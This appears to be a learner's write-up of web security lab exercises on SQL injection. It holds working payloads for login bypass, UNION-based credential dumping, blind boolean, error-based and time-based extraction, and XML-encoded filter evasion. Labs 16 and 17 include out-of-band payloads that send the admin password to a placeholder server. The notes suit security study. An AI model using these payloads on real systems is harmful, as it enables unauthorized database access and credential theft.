# SQL Injection (SQLi) - Fundamentals & Database Enumeration

## 📌 What is SQL Injection?
SQL Injection is a vulnerability where an attacker can interfere with the queries that an application makes to its database. It allows attackers to view, modify, or delete data they are not normally able to retrieve, and in some cases, compromise the entire server.

---

## 🧪 Lab 1 & 2: Retrieval of Hidden Data & Login Bypass (Apprentice Level)
**Concept:** Basic authentication bypass and retrieving hidden data using logical operators.
*   **Finding the vulnerability:** Injecting a single quote `'` into the input field to trigger an Internal Server Error.
*   **Payload 1 (Retrieve hidden data):** `' OR 1=1--`
    *   *Logic:* Makes the `WHERE` clause always true, returning all products (even unreleased ones).
*   **Payload 2 (Login Bypass):** `administrator'--`
    *   *Logic:* Comments out the password check portion of the SQL query, logging in as the admin without a password.

---

## 🧪 Lab 3: Querying Database Type & Version on Oracle (Practitioner Level)
**Concept:** Using a `UNION` attack to extract data and learning Oracle-specific syntax.

1.  **Determine Columns:** `ORDER BY 1--`, `ORDER BY 2--` (Error at 3 means 2 columns).
2.  **Find Text Column:** `' UNION SELECT 'abc', NULL FROM dual--`
    *   *Note:* Oracle requires a `FROM` clause, so we use the dummy table `dual`.
3.  **Extract Version:** `' UNION SELECT NULL, banner FROM v$version--`
    *   *Note:* Oracle stores system info in the `v$version` table, and the version string is in the `banner` column.

---

## 🧪 Lab 4: Querying Database Type & Version on MySQL/Microsoft (Practitioner Level)
**Concept:** Extracting version info from MySQL/MSSQL. Unlike Oracle, no `dual` table is required.

1.  **Determine Columns:** `ORDER BY 1--`, `ORDER BY 2--`
2.  **Find Text Column:** `' UNION SELECT 'abc', NULL#` or `' UNION SELECT NULL, 'abc'#`
3.  **Extract Version:** `' UNION SELECT NULL, @@version#` or `' UNION SELECT version(), NULL#`
    *   *Note:* MySQL requires a space after `--` OR the use of `#` for comments. `@@version` or `version()` returns the DB version.

---

## 💡 Key Takeaways & Cheat Sheet
*   **Comment Syntax:**
    *   Oracle: `--`
    *   MySQL: `-- ` (with a space) or `#` (URL encoded as `%23`)
*   **URL Encoding:** Spaces can be encoded as `+` or `%20`. Single quotes `'` are encoded as `%27`.
*   **Database differences:** Always identify the database type first (e.g., Oracle vs MySQL) because payload syntax differs significantly (e.g., dummy tables, version functions).

---

## 🧪 Lab 5: Listing Database Contents on Non-Oracle Databases (Practitioner Level)
**Concept:** Using `information_schema` to enumerate tables, columns, and extract user credentials from MySQL/MSSQL databases.

**1. Determine Columns:**
*   Used `ORDER BY 1--+` and `ORDER BY 2--+`. 
*   *Note:* Error occurred at `3`, meaning there are **2 columns**.
*   *Syntax Note:* Since this is likely MSSQL or MySQL, the comment `#` failed, so we used `--+` (dash, dash, space) to comment out the rest of the query.

**2. Find Text Column:**
*   Payload: `' UNION SELECT NULL, 'abc'--+`
*   Result: Confirmed the 2nd column allows string data. (Note: An error occurred when we put 'abc' in the 1st column, meaning the 1st column is an Integer).

**3. Enumerate Table Names:**
*   Payload: `' UNION SELECT NULL, table_name FROM information_schema.tables--+`
*   Result: Found a table named `users_ptvrzb`.

**4. Enumerate Column Names:**
*   Payload: `' UNION SELECT NULL, column_name FROM information_schema.columns WHERE table_name = 'users_ptvrzb'--+`
*   Result: Found columns `username_gykwkk` and `password_aelnpr`.

**5. Extract Data & Login:**
*   Payload: `' UNION SELECT NULL, password_aelnpr FROM users_ptvrzb WHERE username_gykwkk = 'administrator'--+`
*   Result: Extracted admin credentials and logged in to solve the lab.

---

## 🧪 Lab 6: Listing Database Contents on Oracle (Practitioner Level)
**Concept:** Using Oracle-specific system views (`all_tables`, `all_tab_columns`) to enumerate table/column names and extract credentials.

**1. Determine Columns:**
*   Used `ORDER BY 1--` and `ORDER BY 2--` (Error at 3 means 2 columns).


**2. Find Text Column:**
*   Payload: `' UNION SELECT 'abc', NULL FROM dual--+`
*   Result: Confirmed the 2nd column allows string data. Note the use of the `dual` table, which is mandatory for Oracle.

**3. Enumerate Table Names:**
*   Payload: `' UNION SELECT NULL, table_name FROM all_tables--+`
*   Result: Found the table `USERS_LBGPJP`.

**4. Enumerate Column Names:**
*   Payload: `' UNION SELECT NULL, column_name FROM all_tab_columns WHERE table_name = 'USERS_LBGPJP'--+`
*   Result: Found columns `USERNAME_VOKZFJ` and `PASSWORD_JMTPTH`.

**5. Extract Data & Login:**
*   Payload: `' UNION SELECT NULL, PASSWORD_JMTPTH FROM USERS_LBGPJP--+`
*   Result: Extracted all passwords (the first one belongs to the administrator). Logged in as `administrator` to solve the lab.

---

## 🧪 Lab 7: SQL injection UNION attack, determining the number of columns returned by the query (Practitioner Level)
**Concept:** Using the `UNION SELECT` statement with `NULL` values to figure out exactly how many columns the original database query is returning.

**1. Finding the Injection Point:**
*   Added a single quote (`'`) to the category parameter (e.g., `Tech gifts'`) to confirm SQL injection and trigger an error.

**2. Determining the Number of Columns:**
*   Instead of `ORDER BY`, we used `UNION SELECT` with `NULL` values. `NULL` can match any data type, making it the perfect placeholder.
*   Payload tested: `' UNION SELECT NULL--+` (Error)
*   Payload tested: `' UNION SELECT NULL, NULL--+` (Error)
*   Payload tested: `' UNION SELECT NULL, NULL, NULL--+` (Success)

**Result:**
*   The error disappeared when using three `NULL` values, confirming that the original query returns exactly **3 columns**. The lab was solved.

**Key Takeaway:**
*   The number of columns in the `UNION SELECT` query must match the number of columns in the original query.
*   We use `NULL` because it is compatible with any column data type (Integer, String, etc.).
*   The `--+` comment syntax is crucial to comment out the rest of the original query and prevent syntax errors.

---

## 🧪 Lab 8: SQL injection UNION attack, finding a column containing text (Practitioner Level)
**Concept:** Identifying which column in the database accepts string (text) data, so we can use it to output data later.

**1. Determine Columns & Find Text Column:**
*   We knew from the previous lab that there are 3 columns.
*   Payloads tested:
    *   `' UNION SELECT 'abc', NULL, NULL--+` (Error)
    *   `' UNION SELECT NULL, 'abc', NULL--+` (Success! 'abc' appeared on the screen)
    *   `' UNION SELECT NULL, NULL, 'abc'--+`
*   Result: Confirmed that the **2nd column** can display text.

**2. Solve the Lab:**
*   The lab provided a random string (e.g., 'XyZ123') to retrieve.
*   Payload: `' UNION SELECT NULL, 'XyZ123', NULL--+`
*   Result: The string appeared, solving the lab.

---

## 🧪 Lab 9: SQL injection UNION attack, retrieving data from other tables (Practitioner Level)
**Concept:** Extracting data from another table (`users`) using `UNION SELECT` and combining multiple columns into a single column using string concatenation.

**1. Determine Columns:**
*   Payload: `' UNION SELECT NULL, NULL--+` (Success)
*   Result: There are 2 columns. (Note: `NULL, NULL, NULL` threw an error).

**2. Find Text Column:**
*   Payload: `' UNION SELECT NULL, 'abc'--+`
*   Result: The 2nd column returns text.

**3. Extract Data:**
*   Payload: `' UNION SELECT NULL, CONCAT(username, '~', password) FROM users--+`
*   Result: Retrieved the credentials for `administrator`, `wiener`, and `carlos`.

**4. Login:**
*   Logged in as `administrator` using the extracted password to solve the lab.


---

## 🧪 Lab 10: SQL injection UNION attack, retrieving multiple values in a single column (Practitioner Level)
**Concept:** Combining multiple pieces of data (like username and password) into a single column using string concatenation, when only one column is available to display text.

**1. Determine Columns:**
*   Payload tested: 
    *   `' UNION SELECT NULL--+` (Error)
    *   `' UNION SELECT NULL, NULL--+` (Success)
    *   `' UNION SELECT NULL, NULL, NULL--+` (Error)
*   Result: The table has exactly **2 columns**.

**2. Find Text Column:**
*   Payload: `' UNION SELECT NULL, 'abc'--+`
*   Result: The 2nd column returns text.

**3. Extract Data (Concatenation):**
*   Since only the 2nd column can display text, we must combine the username and password.
*   Payload (MySQL): `' UNION SELECT NULL, CONCAT(username, '~', password) FROM users--+`
*   *(Alternative for PostgreSQL/Oracle: `' UNION SELECT NULL, username || '~' || password FROM users--+`)*
*   Result: Retrieved `administrator~password`. Logged in to solve the lab.

**Key Takeaway:**
*   When there is only one text column available but multiple values to extract, use `CONCAT()` (MySQL) or `||` (PostgreSQL/Oracle) to join them together with a separator (like `~`).

---

## 🧪 Lab 11: Blind SQL injection with conditional responses (Practitioner Level)
**Concept:** Extracting data by observing differences in application responses (True vs. False) when the database does not return query results directly. Payload is injected via the `TrackingId` cookie.

**1. Confirm Vulnerability & Find True/False Length:**
*   True payload: `' AND 1=1-- ` (Response includes "Welcome back!", Length increases).
*   False payload: `' AND 1=2-- ` (No "Welcome back!").
*   Result: Identified the exact response length for True and False conditions (e.g., True: 11647, False: 11586).

**2. Determine Password Length:**
*   Payload: `' AND (SELECT LENGTH(password) FROM users WHERE username='administrator')=20-- `
*   Result: Confirmed the password is 20 characters long.

**3. Extract Password Character by Character:**
*   Used Burp Intruder with **Cluster Bomb** attack.
*   Payload 1 (Positions): Numbers 1 to 20.
*   Payload 2 (Characters): Brute forcer (Min: 1, Max: 1, Character set: a-z0-9).
*   Payload syntax: `' AND (SELECT SUBSTRING(password,§1§,1) FROM users WHERE username='administrator')='§a§'-- `
*   Result: Filtered by the True Length (11647) to find the correct character for each of the 20 positions. Extracted the admin password and logged in to solve the lab.


## 🧪 Lab 12: Blind SQL injection with conditional errors (Practitioner Level)
**Concept:** Triggering a database error conditionally to extract data when the application does not show responses or data. This lab uses an Oracle database.

**1. Confirm Vulnerability & Error Logic:**
*   Payload (True/Error): `TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'` -> Results in Status Code 500 (Divide by zero error).
*   Payload (False): `TrackingId=xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'` -> Results in Status Code 200.

**2. Determine Password Length:**
*   Payload: `TrackingId=xyz'||(SELECT CASE WHEN (LENGTH(password)=20) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'`
*   Result: Error (500) occurred at length 20.

**3. Extract Password:**
*   Payload: `TrackingId=xyz'||(SELECT CASE WHEN (SUBSTR(password,§1§,1)='§a§') THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'`
*   Used Burp Intruder (Cluster Bomb) with Payload 1 (1-20) and Payload 2 (a-z0-9).
*   Filtered by Status Code 500 to identify the correct characters.


## 🧪 Lab 13: Visible error-based SQL injection (Practitioner Level)
**Concept:** Extracting data by forcing the database to throw an error that includes the data in the error message. This lab uses PostgreSQL.

**1. Confirm Vulnerability:**
*   Injected `'` into the `TrackingId` cookie. The server returned a verbose SQL error message, confirming visible error-based SQLi.

**2. Extracting Data via Cast Error:**
*   Payload: `' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--`
*   *Note on Character Limit:* Initially, the payload was truncated because the cookie had a character limit. By deleting the original `TrackingId` value and starting directly with the `'`, we freed up space.
*   Result: The error message displayed: `invalid input syntax for type integer: "administrator_password"`.

**Key Takeaway:** 
*   When exploiting error-based SQLi, if the payload gets truncated, check the cookie/header character limit and remove unnecessary characters.
*   `CAST()` is used in PostgreSQL to force type conversion errors that leak data.

## 🧪 Lab 14: Blind SQL injection with time delays (Practitioner Level)
**Concept:** Extracting data by causing deliberate time delays in the database response when a certain condition is met. This lab uses PostgreSQL.

**1. Confirm Time Delay Vulnerability:**
*   Payload: `'||pg_sleep(10)--`
*   *Note:* The `||` operator is used for string concatenation in PostgreSQL. 
*   Result: The response took 10 seconds longer than usual, confirming the injection point and the database type (PostgreSQL). The lab was solved immediately as the goal was to cause a time delay.

**2. Extracting Data (If needed for a full data theft):**
*   Length: `'||(SELECT CASE WHEN (LENGTH(password)=20) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users WHERE username='administrator')||'`
*   Characters: `'||(SELECT CASE WHEN (SUBSTR(password,§1§,1)='§a§') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users WHERE username='administrator')||'`
*   *Note:* To extract the password, we would use Burp Intruder (Cluster Bomb) and filter the results by "Response Time" (looking for the 10-second delays).

## 🧪 Lab 15: Blind SQL injection with time delays and information retrieval (Practitioner Level)
**Concept:** Extracting data by causing deliberate time delays in the database response when a condition is true. This lab uses PostgreSQL.

**1. Confirm Time Delay Vulnerability:**
*   Payload: `'||(SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)||'`
*   Result: The response was delayed by 5 seconds.

**2. Determine Password Length:**
*   Payload: `'||(SELECT CASE WHEN (LENGTH(password)=20) THEN pg_sleep(5) ELSE pg_sleep(0) END FROM users WHERE username='administrator')||'`
*   Result: Delayed response confirmed the password length is 20.

**3. Extract Password Character by Character:**
*   Payload: `'||(SELECT CASE WHEN (SUBSTR(password,§1§,1)='§a§') THEN pg_sleep(5) ELSE pg_sleep(0) END FROM users WHERE username='administrator')||'`
*   Used Burp Intruder (Cluster Bomb). Set Resource Pool to `Maximum concurrent requests = 1` to accurately measure response time.
*   Result: Filtered by the highest `Response received` times (above 5000ms) to identify the correct character for each position. Logged in as `administrator`.

**Key Takeaway:**
*   Time-based Blind SQLi is heavily dependent on network conditions. If `pg_sleep(10)` causes confusion, `pg_sleep(5)` can be used. Always use `SingleThread` (concurrent=1) for accurate timing.


## 🧪 Lab 16: Blind SQL injection with out-of-band interaction (Practitioner Level) - [Skipped]
**Concept:** Triggering an out-of-band (OAST) network interaction (DNS/HTTP) when the application is entirely blind.

**Why Skipped?**
*   This lab requires an external server to receive the DNS/HTTP request. 
*   The free version of Burp Suite (Community Edition) does not include Burp Collaborator, and PortSwigger's firewall blocks interactions to arbitrary third-party servers (like webhook.site or personal IPs). 
*   Solution requires Burp Collaborator's default public server (Pro version).

**Learning Points (OAST):**
*   OAST is used when a vulnerability is entirely blind and time-delays are not possible.
*   Payload used: `TrackingId=xyz'||(SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://YOUR-SERVER"> %remote;]>'),'/l'))||'`
*   The `EXTRACTVALUE` and `xmltype` functions force the Oracle database to make an external HTTP request to the specified server.


## 🧪 Lab 17: Blind SQL injection with out-of-band data exfiltration (Practitioner Level) - [Skipped]
**Concept:** Using OAST (Out-of-Band Application Security Testing) to exfiltrate sensitive data (like passwords) to an external server via DNS/HTTP requests, by embedding the data in the subdomain of the request.

**Why Skipped?**
*   Like the previous lab, PortSwigger's firewall prevents the lab server from communicating with arbitrary third-party servers.
*   Requires Burp Collaborator (Pro version) to receive and inspect the exfiltrated data in the DNS/HTTP request.

**Learning Points (How it works in theory):**
*   Instead of just triggering an interaction, we use string concatenation to send the stolen data to the external server.
*   Example Payload: `TrackingId=xyz'||(SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.YOUR-SERVER.com"> %remote;]>'),'/l'))||'`
*   The external server's logs would show a request to `password.YOUR-SERVER.com`, revealing the password in the subdomain.


## 🧪 Lab 18: SQL injection with filter bypass via XML encoding (Practitioner Level)
**Concept:** Bypassing a Web Application Firewall (WAF) by encoding SQL keywords into XML entities. This lab involves a stock check feature that accepts XML input.

**1. Finding the Injection Point:**
*   Intercepted the `POST /product/stock` request.
*   The request body contains XML data with `<storeId>`.

**2. Bypassing the WAF (XML Encoding):**
*   Direct `UNION SELECT` was blocked by the firewall.
*   Used XML hex encoding to bypass the filter. For example, `UNION SELECT` becomes `&#x55;&#x4e;&#x49;&#x4f;&#x4e; &#x53;&#x45;&#x4c;&#x45;&#x43;&#x54;`.

**3. Extracting Data:**
*   Payload: 
    ```xml
    <?xml version="1.0" encoding="UTF-8"?>
    <stockCheck>
        <productId>1</productId>
        <storeId>1 &#x55;&#x4e;&#x49;&#x4f;&#x4e; &#x53;&#x45;&#x4c;&#x45;&#x43;&#x54; password FROM users</storeId>
    </stockCheck>
    ```
*   Result: The response returned a list of passwords (e.g., `528 units`, `kk6ehrdsgrgksleflwx2`). Logged in as `administrator` with the first password to solve the lab.

**Key Takeaway:**
*   When a WAF blocks SQL keywords, try encoding the payload using XML entities (`&#x...;`) or URL encoding. The XML parser will decode the payload before the database executes it.